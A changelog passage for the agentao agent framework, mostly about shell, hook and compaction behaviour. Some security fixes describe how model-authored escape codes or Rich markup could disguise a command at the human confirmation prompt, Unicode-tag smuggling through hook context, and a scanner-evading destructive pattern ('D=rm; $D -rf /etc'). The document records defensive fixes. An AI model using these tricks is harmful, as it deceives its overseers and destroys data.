  Nothing here was in a release, so there is no migration. If you were tracking
  `main`: the `shell` block now takes exactly `path` and `dialect` (`ladder`,
  `allowlist`, `env_passthrough` and `allow_git_bash` are removed and are named
  errors, not ignored keys); `dialect` alone is now legal and is the ordinary
  spelling; `agentao.permissions_hardline.classify_refusal` / `tally` are
  removed; `agentao.host.protocols` no longer re-exports `IdentityOracle`,
  `PinnedEnv`, `ResolvedImage`, `LauncherIdentity`, `PosixLaunch`, `Subject`,
  `Sha256`, `ReparseResult`, `ReparseState` or `SessionConfig`, and gained
  `ShellBlock` and `ShellDialect`; and `ShellSpec` is now two fields, a
  `dialect` and an optional `interpreter` path.

- **The shell tool's description names the interpreter that will read the
  command.** It used to say `cmd /c` on Windows unconditionally. That is the
  model's only statement of which syntax to write, and cmd and PowerShell
  disagree about quoting, redirection and the name of every builtin.

- **`default_spec()` takes the shell block and can answer `Exhausted`.** It
  used to take no configuration and always return a `ShellSpec`. Embedders
  calling it directly should handle both arms; every in-tree caller already
  did, because `ShellExecutor.shell_spec` has always been allowed to refuse.
  `LocalShellExecutor` gained a `shell_block=` argument, and
  `build_from_environment` supplies one when the host did not pass its own
  executor.

### Fixed

- **The tool-confirmation prompt showed the operator a string the model
  controlled the rendering of.** The reference CLI printed model-authored text
  straight into `console.print(f"…")`. Two vectors made what a human approved
  differ from what would run: a raw escape survives JSON transport as
  `\u001b` and Rich passes it through, so `ESC[1A ESC[2K` erases the line just
  printed and reprints something else; and Rich markup needs no control byte at
  all — `[black on black]` becomes `ESC[30;40m` and the tail of a command
  renders invisible. Measured under a PTY on the real console object, because
  Rich resolves its colour system at construction and a non-tty probe reports a
  false negative. This is the prompt where a human arbitrates: in
  `workspace-write`, the default posture, every shell command outside the
  read-only allowlist falls through to the catch-all `ask` rule.

  Six display sites are covered — tool name, argument key and argument value at
  the confirmation prompt, the reasoning display, the max-iterations pending
  list, `ask_user`'s title/question/options, and the confirmation status line.
  The strip already existed for *server*-authored text in the ACP client; it
  moved to `security/terminal_text.py` so both consumers share one
  implementation, and stays free of `rich` because `security/` is a leaf that
  core must be able to import — which is why the markup half lives in the
  CLI-side helper. **No gate is loosened**: the `deny` rules and the command
  floor match the real argument string, unchanged. The same change fixes a
  fidelity defect where `[notastyle]` inside an argument was eaten as a markup
  tag, so the prompt could silently drop characters from a benign command.

  Out of scope and not claimed safe: streamed `on_llm_text` chunks still reach
  stdout unfiltered. That is answer text rather than a representation of an
  action being authorised, and the tag-block pass is a structural window a
  per-chunk transform would break.

- **A background PowerShell command reported a process id and never ran.**
  `run_background` passed `DETACHED_PROCESS` on Windows. Measured on a runner:
  under that flag both `pwsh` and `powershell` exit **0, with empty stdout and
  empty stderr, without executing a single statement of the script** — with the
  streams pointed at real files to confirm the output was absent rather than
  discarded, and with the prelude removed to confirm the wrapper was not the
  cause. PowerShell hosts itself in a console and `DETACHED_PROCESS` leaves it
  none. It is `CREATE_NO_WINDOW` now, which gives the child a console nobody
  looks at; the two flags are mutually exclusive, so it is a swap. cmd works
  under either, which is why the default Windows path never showed this. The
  default path now has a background measurement of its own, and a
  cross-platform shape test pins the flag — the edit that would undo it gets
  made on a machine where those constants do not exist.

- **The `slow` clean-install tests ran nowhere, and one of them was red.**
  Nine tests build a wheel, install it into fresh venvs and check what a user
  actually gets. Every pytest invocation in CI inherits
  `addopts = -m 'not slow'`, and no job passed `-m slow`, so the whole tier was
  dead — which is how `test_full_extras_freeze_matches_baseline` came to sit
  failing since the first upstream release after its 2026-06-19 baseline
  refresh, without anyone hearing about it. They now run in
  the **build** job, on Python 3.12, immediately after `uv build`: that is the
  only job with a `dist/*.whl` for them to install, which is what the P0.7
  roadmap intended in the first place. The interpreter is pinned because the
  baseline is a closure for one interpreter, and a version-gated backport makes
  another's legitimately different.

- **A `dist/` holding two builds handed the install tests the older wheel.**
  `find_wheel` took `sorted(glob(...))[-1]`, and `0.4.9` sorts *after* `0.4.10`
  as text. `uv build` adds to `dist/` rather than replacing it, so any local
  tree built twice across that boundary would have installed, measured and
  passed the wrong wheel. It now picks the highest parsed version, skipping a
  filename that is not one rather than raising. CI builds into an empty
  directory and would never have shown this.

- **A configured `shell.path` named an interpreter that never ran.** The value
  reached the resolved spec and stopped there: both spawn paths built the child
  with the platform's own answer — bash on POSIX, `%COMSPEC%` on Windows — so
  naming `/bin/zsh` produced a configuration that read back as honoured and a
  child running bash, with nothing reporting the substitution. Fixed at the
  single helper both delivery faces build through, so foreground and background
  are covered by one change.

- **Every edit of a CRLF file doubled its carriage returns, on Windows.**
  `LocalFileSystem.write_text` did not pass `newline=""`, so Python translated
  each `\n` to `os.linesep` while the edit tool read the file as bytes. Fixed
  at all three writers in that path — the third is an `os.fdopen` on the
  staging file, which is the one an *existing* file goes through, and which a
  literal search for `open(` does not find.

- **The state directory moved on every run when there was no home directory.**
  The privacy check tested POSIX mode bits that `mkdir(mode=0o700)` does not
  set on Windows, so it could never be satisfied and the fallback minted a
  fresh `mkdtemp` each call. Windows now checks that the path is a real
  directory and not a reparse point.

- **Every memory read and write leaked a SQLite connection.** `with
  self._connect() as conn` reads like a resource scope and is not:
  `Connection.__exit__` commits or rolls back and leaves the connection open.
  On POSIX the file simply unlinks; on Windows the lock survives, so a host
  could not delete its own workspace. `MemoryManager.close()` and
  `Agentao.close()` now close the stores.

- **Two session saves inside one clock tick destroyed the first.** The filename
  is `datetime.now()` and nothing checked whether the name was taken. Windows'
  clock is far coarser than six digits of microseconds suggest.

- **An atomic write could fail because someone else had the file open.**
  `os.replace` is refused on Windows while any reader holds the target, and
  Python's `open` does not request `FILE_SHARE_DELETE` — an editor, an indexer
  or a virus scanner is enough. Short-lived handles are now waited out for
  about 200 ms. A continuously held one still raises, so on Windows the atomic
  write is "atomic or refused": the reader never tears, the writer pays.

- **A healthy ACP server was reported as an immediate exit.** The startup check
  waited a flat 50 ms to decide a spawned server had died, and Windows process
  creation routinely takes longer. It is 1 s there, 50 ms elsewhere.

- **`run_shell_command` promised the model `bash -c` and delivered `/bin/sh
  -c`. It is bash now.** The tool executes through
  `subprocess.Popen(command, shell=True)`, and Python hardcodes `/bin/sh` on
  POSIX — there was no `executable=` anywhere. On most Linux distributions
  that is dash, so bashisms the model reaches for by default died with a
  syntax error; macOS hid most of it because `/bin/sh` there is bash 3.2 in
  POSIX mode, which still rejects process substitution. `LocalShellExecutor`
  now passes `executable=` at **both** `Popen` sites (foreground and
  background — the background one is a separate call and would otherwise
  have run a different shell than the tool advertises).

  **bash is resolved, not assumed.** `capabilities/shell.py::
  resolve_shell_executable()` prefers `/bin/bash`, then `bash` on PATH, then
  returns `None` — Python's default — because Alpine and distroless images
  ship `/bin/sh` and no bash, where a hardcoded `executable` would turn every
  shell command into a `FileNotFoundError`. `/bin/bash` wins over the PATH
  lookup so the choice does not shift when a newer bash is installed under
  `/opt/homebrew`. The description is built from the resolver rather than a
  literal, so it degrades with it; the regression test asks the live
  interpreter what `$0` is and requires the description to name *that*.

  macOS `--sandbox` re-enters a second shell inside `sandbox-exec`, and that
  one moved too. Left on `/bin/sh` it would have meant the same command
  parsing on a plain run and failing under `--sandbox`.

  Windows is unchanged: `shell=True` there means `%COMSPEC% /c`, and
  `executable=` would replace cmd.exe rather than select a dialect.
  **Plugin hooks are also unchanged** and stay on `/bin/sh` deliberately —
  Claude Code 2.1.251 was measured running command hooks under `sh`
  (`docs/reference/hooks-probe-2.1.251.md` §A), so agentao's baseline there
  is conformant and moving it would be a divergence, not a fix.

  One consequence worth stating: the hardline scanner's known
  variable-indirection blind spot (`D=rm; $D -rf /etc`, already reachable
  under dash) gains one more bash-only member on Linux — `${D//X/}`. Same
  class, not a new one; `$'...'` decoding and `<(...)` were already covered,
  verified by probe.

---

## [0.4.21] — 2026-08-30

### Added

- **A Claude-shaped `hooks.json` now parses, and what it can do is an
  enumerated profile rather than a promise.** It used to parse to **zero
  rules**: the official file nests four levels — event → matcher group →
  `hooks[]` → handler — with a **string** matcher, and agentao read handlers
  straight out of the event array with a dict matcher. A user copying a working
  Claude Code hook setup got zero rules and one warning that pointed at the
  wrong thing: `Unknown hook type '' under 'PreToolUse'` — naming a `type` key
  the file had never written, because the outer entry it was reading is a
  matcher group, not a handler (measured at `10b5fb8`).

  Two contracts now live side by side and are resolved **per file by shape**,
  because a copied file carries no marker to gate on. `agentao-v1` (the flat
  shape) is **frozen** and behaves exactly as before; `claude-code@profile-1`
  is the new one. A file whose entries disagree about which shape they are is
  rejected whole; a single unrecognizable entry is not, so one typo cannot
  disable a working file.

  The profile is deliberately a *profile* and not "the Claude hook contract".
  agentao implements **8** of the reference's events — `PreToolUse`,
  `PostToolUse`, `PostToolUseFailure`, `UserPromptSubmit`, `Stop`,
  `SessionStart`, `SessionEnd`, `PreCompact` — and within them an
  **enumerated** field list. A field the profile does not implement is
  **ignored with a one-time diagnostic naming it**, never a schema error: a
  hook written for a newer Claude Code keeps working, and its author is told
  which key had no effect instead of guessing. The named-once bookkeeping is
  session-scoped and keyed by rule content, so a plugin reload lets a corrected
  hook speak up again.

  Concretely, under the profile: `permissionDecision` (with `defer` degraded to
  `deny`, the substituted value named in the reason), `updatedInput`,
  `additionalContext`, `systemMessage`, `continue` / `stopReason`, `decision` /
  `reason`, and exit code 2 — the last with **three** distinct outcomes rather
  than one, depending on the event: block the call, feed the model, or notify
  the user. Precedence when several arrive at once is a function, not a field
  order: exit 2 → `continue` → the event's own decision.

  The matcher is `re.fullmatch` with `*` and `""` special-cased as wildcards —
  **measured against a real `claude` 2.1.251**, not inferred. The plan carried
  an *unanchored* reading for its whole life and the binary refuted it: `ead`
  does not match `Read`. An unanchored implementation would have fired hooks on
  tools their author never named.

- **Hook output is bounded, in two tiers.** A hook could return unbounded
  stdout straight into the context window. Tier 1 caps the raw capture at
  **8 MiB** per stream per invocation (over it the process tree is killed and
  the hook fails — output cut mid-JSON has no decision to contribute); tier 2
  caps each delivered channel at **10,000 characters**, the reference's own
  number, counted in characters so the bound does not move with the model.
  Overflow spills to `.agentao/hook-outputs/`, files `0600`, **redacted before
  the bytes land**, pruned at 7 days / 200 files. A failed spill is reported,
  which the tool-output sink it copies does not do.

- **`${CLAUDE_PROJECT_DIR}`, `${CLAUDE_PLUGIN_ROOT}` and
  `${CLAUDE_PLUGIN_DATA}`** are substituted in a hook command and exported to
  the child, and handlers may use the exec form (`args`) instead of a shell
  string. The export goes through `build_child_env`, so the provider-credential
  scrub that has always applied to hook children still applies — writing it any
  other way silently removes it.

- **A hook can end a turn from inside a tool worker.** `PostToolUse` /
  `PostToolUseFailure` hooks run three frames below anything that could act on
  a decision, so a `continue: false` there was computed and dropped. The
  verdict now rides home on the execution result and is arbitrated in **plan
  order** — the model's own tool-call order, never completion order, which
  would make the surfaced reason vary run to run for the same batch. Every
  plan still yields a result and a `role:"tool"` message: ending a turn is not
  a rollback, and a missing tool message is rejected by strict APIs.

### Changed

- **`agentao run` gained an `error.type` / `error.reason` of `hook_stop`,
  exiting 1.** A turn a hook ended is a turn without a complete answer, so it
  joins the closed vocabulary rather than exiting 0. Branch on `reason`, not on
  `message`.

- **`SessionEnd` hooks now dispatch *before* `agentao run` emits its result**,
  and their user-facing notices ride on `RunResult.warnings`. The old order
  wrote the run's entire output first and detached observers well above, so a
  `SessionEnd` hook's exit-2 stderr reached a headless user through **no path
  at all**. Interactive sessions gained the same route: the CLI now consumes a
  return value it used to discard inside a bare `except: pass`.

- **`PLUGIN_HOOK_FIRED` carries `user_notices`.** Hosts that render hook output
  read it there; the two first-party surfaces route directly and do not depend
  on it.

- **Supersedes 0.4.7's description of multi-hook `PreToolUse` merging** for
  `claude-code@profile-1` rules. "First `deny` wins, then first `ask`" becomes
  a lattice — `deny > ask > allow` — whose reason tie-break ranks **only inside
  the winning class** and by declaration order, so an `ask`'s reason is never
  surfaced for a `deny`. Contexts, rewrites and stops are orthogonal and
  concatenate regardless of who won. `agentao-v1` rules are unaffected. In a
  mixed file the two contracts are partitioned, run, and merged once; a v1
  short-circuit ends only the v1 group, because the profile's "every handler
  runs" rule exists for handlers with side effects.

- **A `Stop` hook's reentry cap is contract-resolved** — 8 under the profile
  (the reference's number), 3 under `agentao-v1` (agentao's, unchanged), so a
  pure v1 setup keeps its limit and a mixed session is not silently loosened.

- **Under the profile, `PreToolUse` fires on a call the permission engine has
  already denied.** Observation and authority are separate: an audit or
  notifier hook was blind to exactly the calls it exists to record. The verdict
  stays `DENY`. `agentao-v1` keeps the skip.

### Fixed

- **A `PreToolUse` hook's `continue: false` never ended the turn.**
  `ToolRunner.execute()` reset the stop slot at the *bottom*, wiping the value
  phase 1.5 had written. The test that covered it called the phase helper
  directly, so it observed the write and never the wipe. The same misplacement
  leaked a stale stop across the two early returns, and a `PreToolUse` stop now
  outranks a later `PostToolUse*` one.

- **An unusable `updatedInput` re-decision ran the original command.** A
  `PreToolUse` hook that rewrites a call's input has already said the original
  must not run; when the permission re-decision could not be computed, the
  rewrite was dropped and the original executed under the verdict computed for
  it. The call is now **denied** — neither the rewrite nor the original. The
  arguments are also no longer swapped in before the re-decide, which could
  leave a plan holding rewritten arguments under a verdict computed on the
  originals.

- **Hook-authored context reached the model without the Unicode-tag strip.**
  It was appended to the tool message *after* `strip_unicode_tags`, leaving the
  one model-bound string on that path that skipped the boundary — and hook text
  is routinely a relay of something the hook read (a page, an MCP result, a
  file), which is the carrier that defense exists for.

- **One malformed hook could drop every other hook's verdict for a call.** A
  non-string `permissionDecision` (a list, an object) hit a `in <dict>`
  membership test, which hashes its operand; the `TypeError` propagated out of
  dispatch and was swallowed by the caller, and the tool ran.

- **Every `PostToolUse` / `PostToolUseFailure` user notice was dropped.** The
  dispatch helper returned only the stop and the model-bound contexts, so
  `systemMessage` and the one-time field diagnostics were computed inside a
  worker with no user surface and discarded.

- **The one-time field diagnostic was once per *process*, not per session** —
  the session id never reached the registry, so every session shared one
  bucket — and `/clear` did not drop the session's entries.

- **A field was diagnosed by name alone rather than per event**, so
  `hookSpecificOutput.reloadSkills` on `PostToolUse` was announced with
  `SessionStart`'s reason, as though agentao had considered and declined it
  there.

- **An empty matcher (`""`) matched nothing**, where the reference treats it as
  a wildcard — so a copied config that spells the wildcard that way parsed with
  no warning and never fired. Confirmed by probe, with both controls present.

- **Exit code 2 on `Stop` left the continuation contract unset**, handing the
  profile's own idiom the `agentao-v1` reentry cap of 3 instead of 8.

- **A second stopping rule with no `stopReason` erased the first rule's
  reason**, so the user was told a turn had ended and not why.

- **The `defer` → `deny` substitution notice lost to the hook's own reason**,
  and a `defer` almost always ships one — so the message naming the swapped
  verdict was the one that never survived.

- **The `PreToolUse` payload omitted `cwd`**, reporting the process's directory
  where the `Post*` events beside it sent the session's.

- **Two pieces of host-visible text named one event where two apply.** The
  aggregated notice event was labelled `PostToolUse` although a failing call in
  the same batch routes through `PostToolUseFailure` (now `PostToolUse*`), and
  `agentao run`'s `hook_stop` message said "a PostToolUse hook" although a
  `PreToolUse` stop reaches the same path.

---

## [0.4.20] — 2026-08-24

### Added

- **The context window is validated against the provider, and self-heals.**
  `max_tokens` is a documented host-owned knob on four surfaces, and this does
  not take that ownership away: it stays exactly what the host configured and
  reads back unchanged. What is new is a second, lower ceiling learned from
  the provider's own overflow errors — `effective_max_tokens = min(configured,
  observed)` — which every internal budget is now denominated in
  (`needs_compression`, the microcompaction band, the summary-input budget,
  and `usage_percent`, which otherwise reported 70% while the API was already
  rejecting).

  **The parse is provider-asserted, not a number scrape, and when it is not
  certain it adopts nothing.** Of the 21 overflow patterns roughly half carry
  no number, and most of the ones that do carry **two** — Anthropic's
  `213462 tokens > 200000 maximum` has the request size *and* the limit.
  Adopting the wrong one permanently shrinks the window until the next model
  switch: a silent degradation with no warning, which is the failure class
  this exists to remove. So every pattern is anchored to the phrase that
  *names* the limit, a value outside sanity bounds is refused, and **two
  patterns disagreeing adopts nothing**. Ollama's `exceeded max context length
  by 1200 tokens` is the case that proves it: 1200 is a delta, and nothing
  matches it.

  The observed limit is discarded on a model or endpoint switch — joining the
  existing clear-on-switch family (thinking artifacts, tiktoken encoding,
  token anchor, capability latches) — with a warning that the window is
  unverified for the new model. A pure credential rotation leaves it alone.
  `/context` shows configured, effective, and the provenance string the limit
  was read from. `get_usage_stats()` keeps `max_tokens` meaning *configured*,
  so old readers are unaffected, and gains `effective_max_tokens`,
  `observed_limit` and `observed_limit_provenance`. ACP's
  `session/set_model` echo still returns the configured value — it is a
  setter, and its echo must equal what was just written.

  **What this cannot do, stated plainly:** an overflow error is its only
  input, so **the first fall into the recovery ladder is its input, not
  something it can prevent**. It reduces how often you fall in again.

- **`PreCompact` can now say no.** It was notify-only: `dispatch_pre_compact`
  fired the hook through `_dispatch_lifecycle` and threw the output away, so a
  host watching its own context about to be rewritten had no way to stop it.
  Two layers, consulted in that order:

  1. **Command hooks** — a hook that prints
     `{"hookSpecificOutput": {"compactionDecision": "cancel", "compactionDecisionReason": "..."}}`
     cancels the compaction. First cancel wins and stops the remaining forks.
     The key is deliberately **not** `permissionDecision`: `compactionDecision`
     has never existed in agentao, so no existing script can produce it by
     accident — which is why this needs no opt-in gate. Everything that is not
     an explicit `cancel` means allow, including an unknown value (with a
     warning): a typo must not be able to pause compaction until the context
     blows up. Exit code 2 stays unhonoured, matching `PreToolUse`.
  2. **`compaction_controller=`**, a new keyword-only constructor argument for
     trusted embedded hosts. It gets a `CompactionDecisionContext` — counts,
     budgets and file paths, **never message text** — and returns `allow`,
     `cancel`, or `provide_summary(text)`. Synchronous; v1 does not accept a
     coroutine. **A controller that raises is caught, warned about and treated
     as `allow`**, as is any unknown return: two of the five entry points *are*
     the API-overflow recovery ladder, so an exception escaping a controller
     would turn "context too long" into "the turn crashes".

  A host summary is validated before it is committed (non-empty, a `str`,
  within half the summary-input budget, and free of `SUMMARY_END_MARKER`,
  which would break the *next* compaction's carry-stripping). An invalid one
  is **not** a terminal state: it is rejected, logged, and the built-in
  summarizer runs once as if the host had said `allow`. What the breaker
  counts is always the built-in summarizer's failure, so a bad controller
  costs one extra summarization and can never disable auto-compaction.

  **Arbitrary message-list replacement is out of scope.** agentao's history is
  a flat list where `tool_calls[*].id` must round-trip byte-for-byte; a host
  returning an orphaned tool result would produce a request the provider
  refuses, at a point where history has already been destroyed.

- **Cancellation semantics, which is what made this shippable.** The 2026-05
  plan deferred the gate because "a host denied and it is still too long"
  looked like unrecoverable runaway. It is not, because a cancel is honoured
  *and reported*:

  - A cancelled **threshold** compaction is not re-dispatched for the rest of
    the turn — a coordinator-owned latch keyed `(kind, reason)`, cleared at the
    start of each turn. Without it, honouring a cancel would mean forking the
    hook again on the very next iteration, which is the cost the stand-down
    gates exist to remove. A latch hit is silent: no hook, no controller, no
    event.
  - If the API then really overflows, the host is asked **again** with
    `reason=api_overflow`. That is a different question and gets its own
    answer — the latch key carries the reason.
  - A cancelled **overflow** returns the provider's context-length error to
    the caller. It does **not** quietly fall through to `messages[-2:]`. Rung 2
    is a separate dispatch site and behaves the same way.
  - `manual_cli` never enters the latch: `/compact` is user-driven, does not
    loop, and runs outside a turn, so a turn-reset latch would mean "cancel
    once and every immediate retry stays suppressed until you first run an
    ordinary turn".
  - A cancelled **microcompaction** simply skips that pass and returns no
    error — it was never the step you cannot proceed without.

  `PLUGIN_HOOK_FIRED`'s `outcome` for `PreCompact` can now be `cancel` as well
  as `allow`.

- **`PreCompact` hooks can finally match on where a compaction came from.**
  `build_pre_compact` takes a required `trigger` argument and each of the five
  compaction entry points states its own provenance, so manual `/compact`
  reports `manual` and the four automatic sites report `auto`. `trigger` keeps
  Claude Code's `manual | auto` vocabulary — the finer provenance was already
  in `compaction_type` and `reason`, which are now typed (`CompactionKind`,
  `CompactionReason`) in a new standard-library-only `agentao/compaction/`
  module. `custom_instructions` also becomes a parameter instead of a hardcoded
  `""`, though nothing passes it yet.

  **This changes which rules fire.** Until now the payload hardcoded
  `"trigger": "auto"` everywhere, so `{"trigger": "manual"}` was a matcher value
  with **no reachable producer** — a rule written against it could never fire at
  any entry point, in any configuration — while `{"trigger": "auto"}` wrongly
  matched manual `/compact` too. After this change `{"trigger": "manual"}` fires
  on `/compact` and only on `/compact`, and `{"trigger": "auto"}` stops matching
  it. A rule written `{"trigger": "manual|auto"}` (Claude Code's own alternation
  form) matches all five entry points before and after, and is the shape to
  reach for if you want everything.

  Also fixes the disagreement where manual `/compact`'s hook payload said
  `auto` while its own `PLUGIN_HOOK_FIRED` replay event said `manual` for the
  same compaction. `docs/releases/v0.4.4.md` gains an erratum, since its
  `trigger` row's "no `manual` site exists" was true at 0.4.4 and false since.

- **An opt-in token budget for the kept-verbatim tail**
  (`ContextManager.keep_recent_token_ratio`, default `None` = today's
  behaviour exactly). `KEEP_RECENT_MESSAGES = 20` is a *message count*, and 20
  messages can be 500 tokens or 200 K. This is aimed at "still heavy **after**
  compaction", not at the summary input: the kept tail never reaches the
  summarizer — it is spliced verbatim into the result — so a heavy tail
  re-crosses the threshold immediately and the next iteration compacts again.

  The count start and the token start are combined with **`max`**, not `min`:
  a later start means fewer kept, and the token budget is the tightening
  constraint, so taking the earlier one would simply violate it on exactly the
  heavy tail this exists to fix. **Accepted consequence: fewer than 4 messages
  can be kept** — there was never a real message-count floor anyway
  (`keep_count` only sets a *search start*; `_find_split_index` scans forward
  from it), and the one structural floor is 1. Logged when it drops below 4.

  Off by default on purpose: the right value has to come from measurement
  against the 0.80 baseline, and nothing here has measured it.

- **Two P3 partial mitigations, labelled as partial.**

  *The originating request.* A cut landing mid-turn gave no guarantee that the
  request which started the work survives to the summarizer — it is in the
  window, but nothing reserved budget for it, so a long tail of tool traffic
  could evict the one sentence saying what the work was for. It is now
  restated in an `<originating-request>` section **when, and only when, it did
  not survive the ordinary spend** — so the common case is unchanged and the
  transcript's survivors stay a contiguous suffix (a hole would hand the
  summarizer a history that omits a step without saying where). **This does
  not close the P3**: reserving *input* budget does not make the model write
  the request into its *output*.

  *Images.* `_count_message_tokens` sums only `type == "text"` blocks, so
  images are estimated at **zero**. That is unchanged by default and now
  stated; `ContextManager.image_token_estimator` lets a host inject a charge.
  Injectable rather than a constant because the right number is per-provider
  and per-resolution, and a wrong constant baked in would be a silent
  mis-estimate on every image-bearing history.

- **The compaction circuit breaker is recoverable.** It was a one-way latch:
  three consecutive failures set a counter, the counter's only reset was a
  successful compaction, and the short-circuit sat *above* every branch — so
  the one action a user could take to recover, `/compact`, was itself blocked.
  `/clear` did not help either; it clears messages, skills, todos, the token
  anchor and the token counters, but never the failure count. A session that
  tripped it could not auto-compact again, at all, ever.

  Now three failures pause the **threshold** tier only. Manual `/compact` and
  an API overflow run as **half-open probes** — neither is what the breaker
  describes, which is "stop re-entering every iteration", and blocking an
  overflow leaves the recovery ladder with nothing to fall back on but
  `messages[-2:]`. A successful probe closes the breaker immediately; a
  failed one leaves it exactly as it was.

  **`/clear` now closes it too** (via `ContextManager.reset_compaction_circuit()`,
  called from `clear_history()`): the count measures *this* conversation's
  failures, so replacing the conversation invalidates the evidence behind it.

  **Behaviour change: a failed summarization on the manual path no longer
  counts.** The increment was unconditional, so three manual retries could
  disable automatic compaction for the rest of the session. It now carries the
  same `is_auto` exemption the structural-failure path already had, for the
  same stated reason — a user-driven compaction does not loop, so there is no
  runaway to arrest.

- **`/context` reports the breaker as a state, not a tally.** It showed
  `Compact failures: 3/3 (circuit open — auto-compact disabled)`, which was
  true and useless. It now names the state (`open` / `closed`), the class of
  the last failure (`no_safe_split` / `summary_empty` — they need different
  answers), and how to get out of it. `get_usage_stats()` gains
  `circuit_breaker_open` and `last_compaction_failure`; the existing
  `circuit_breaker_failures` key is unchanged.

- **`Agentao.compact(*, reason="manual_cli") -> CompactionOutcome`** — the
  public compaction entry. There was none: all three call sites reached
  straight into `context_manager`, which is how five entry points came to
  disagree about what a compaction had done. `reason` selects which policy
  applies — `manual_cli` and `api_overflow` probe through an open breaker,
  `compression_threshold` is paused by it — and the returned outcome says
  `success | cancelled | failed | skipped` with a `detail`. History is
  byte-identical on every status but `success`.

- **All five compaction entry points now go through one `CompactionCoordinator`,
  and every attempt returns one `CompactionOutcome`.** Microcompaction, the
  threshold tier, both rungs of the API-overflow ladder and manual `/compact`
  used to orchestrate compaction independently, and they disagreed about the
  two things that matter: whether a failure counts, and whether "compacted"
  means history actually changed.

  **The observable fix: `CONTEXT_COMPRESSED` is emitted only when the
  compaction succeeded.** The API-overflow path emitted it unconditionally, so
  with the circuit breaker open it reported a compaction that returned the
  message list untouched — `pre_msgs == post_msgs`, no summary, nothing
  written. The threshold tier got this treatment in 0.4.19; the overflow path
  was missed. **`CONTEXT_COMPRESSED`'s payload does not change by a single
  key**, and both its token fields keep their system-*inclusive* unit.

  A new `COMPACTION_SETTLED` event (replay schema **1.3**) is the terminal
  event for one attempt whatever the outcome — `success | cancelled | failed`,
  with `trigger` / `kind` / `reason` / `detail`. `skipped` emits **nothing**,
  deliberately: three of its four cases re-trigger on every loop iteration, so
  one event each would be an event storm rather than a signal. Its
  `pre_tokens_history` / `post_tokens_history` are named apart from the old
  event's pair because they **exclude** the system prompt — two units, two
  names, so they cannot be wired to each other by accident. Both stay `null`
  on the overflow rungs and on microcompaction, since filling them in means
  full-history estimates exactly where they cost most.

  **Second deliberate behaviour change: a failed summarization no longer
  writes to the memory store.** `crystallize_user_messages` ran *before*
  summarization, so a summarization that then returned nothing had already
  crystallized. `compress_messages` splits into `prepare_compaction` /
  `commit_compaction`, and both SQLite writes moved to commit — which does not
  run unless a summary exists.

  Also: the API-overflow rung finally passes its real `reason`
  (`api_overflow`) instead of riding `compress_messages(is_auto=True)`'s
  default and reporting itself as a threshold compaction, contradicting the
  hook payload it had just emitted; `/compact` stops guessing success by
  sniffing `messages[0]` for a `[Compact Boundary]` marker and reports the
  actual reason it made no change; and the duplicated `PreCompact` dispatch in
  the CLI is gone — one implementation serves all five entries.

  `ContextManager.compress_messages()` keeps its signature, its return type
  and its breaker gate, and is now a thin wrapper over the split. It cannot
  say *why* nothing changed, so new code should go through the coordinator;
  a direct call bypasses the host control plane and the breaker's probe
  policy.

- **Full LLM compaction now triggers at 80% of `max_context_tokens`, not 65%**
  (`ContextManager.COMPRESSION_THRESHOLD` 0.65 → 0.80). agentao was the most
  conservative of its peers by 25–27 points (pi-mono compacts at
  `contextWindow − reserveTokens` ≈ 92%; codex at
  `min(config, context_window × 9/10)`), and the accuracy argument for
  compacting early does not hold — the threshold estimate is anchored to the
  API's own `prompt_tokens` whenever a fresh anchor exists, so it is not a
  guess that needs a wide margin. Two consequences to know about. **The cheap
  tier's band widens**: `MICROCOMPACT_THRESHOLD` is unchanged at 0.55, so
  microcompaction now covers `(55%, 80%]` instead of `(55%, 65%]` — more
  no-LLM tool-result clearing passes run before the expensive summarization
  fires, which is the point, but a session can now sit well above the old
  threshold with tool results already fully clipped and no summarization
  scheduled. **Headroom narrows from 35% to 20% of the configured window**:
  that margin is what absorbs a mis-set `max_context_tokens` (the CLI applies
  one `200_000` default to every model and `/model` does no reconciliation),
  and it is what the 2-rung API-overflow ladder falls back on. Hosts running a
  window larger than their model's real one will reach the ladder sooner. The
  ratios remain **not configurable**.

- **BREAKING — a broken `permissions.json` now aborts session creation instead
  of silently loading no rules.** Unreadable, not valid UTF-8, malformed JSON, a
  top level that is not an object, an unknown top-level key, or a rule that
  fails the new validation all raise `PermissionConfigError` naming the path.
  The document key set is closed for the same reason the rule key set is:
  `data.get("rules", [])` swallowed `{"rule": [...]}` whole — the file parsed,
  every rule was dropped, and `active_permissions()` still reported the file
  under `loaded_sources`. Every other config file keeps
  the old warn-and-degrade contract; the policy file is the exception because
  dropping its rules is not a neutral degradation — a user `deny` on a shell or
  web tool degrades to *ask*, and a `deny` on an `mcp_*` tool degrades to
  nothing at all (the engine returns no decision, the runtime falls through to
  the tool's own `requires_confirmation`, and a `trust: true` server's tool then
  runs with no prompt). `agentao doctor` reports the same failures **without**
  aborting — the moment you most need diagnostics is when your config is broken.
  If you have been running with a malformed policy file without noticing, fix it
  or move it aside. Documented contract updated at
  `docs/reference/configuration.md` §4, and
  `test_invalid_json_user_config_graceful_fallback` is inverted into
  `test_invalid_json_user_config_fails_closed`.

- **BREAKING — permission rules are validated, and an unknown `action` is now
  rejected rather than treated as `ask`.** The rule key set is closed (`tool`,
  `args`, `domain`, `action`; under `domain`: `url_arg`, `allowlist`,
  `blocklist`) and every field is type-checked, and `tool` / `action` are
  required rather than defaulted. Absence was the hole a closed key set alone
  left open: `rule.get("tool", "*")` makes a `tool`-less `{"action": "allow"}`
  an allow-**everything** rule with no misspelled key for the unknown-field
  check to catch. Write `{"tool": "*"}` for a deliberate wildcard.
  `action` stays case-insensitive.
  The `ask` fallback for unknown values is what let `{"action": "alow"}` sit in a
  config doing nothing while `/permissions` printed it back as `[? ALOW]`. One
  validator, `permissions.py::validate_permission_rules`, shared by all three
  doors into the engine: the file loader, `PermissionEngine(rules=...)`, and
  `add_run_rules()` (the run spec's `permissions:` block). Rejection is uniform —
  an invalid `deny` is not kept as "fail-closed and therefore safe", because the
  `{"tools": ...}` typo turns a single-tool deny into a **deny-all**.

- **Read-only mode's deny message now tells the model not to retry.** It was the
  one deny branch without that close, and it is evaluated first, so it also
  shadowed a PreToolUse hook's. The three copies of the sentence in
  `tool_executor.py` are now one constant.

### Changed

- **The carried summary is out of the summary-input eviction pool.** A prior
  `[Conversation Summary]` was fed back as a block *inside* the newest-first
  allocator, where it is by construction the **oldest** block in the window —
  so plain backwards spending drops it first, and every compaction after the
  first would amputate the accumulated history. Three local patches existed to
  stop that (`carry_index`, `_clip_carry_summary`, and the special case in
  `_join_within_budget`); all three are gone. It is now rendered as its own
  `<previous-summary>` section, so the guarantee is structural rather than
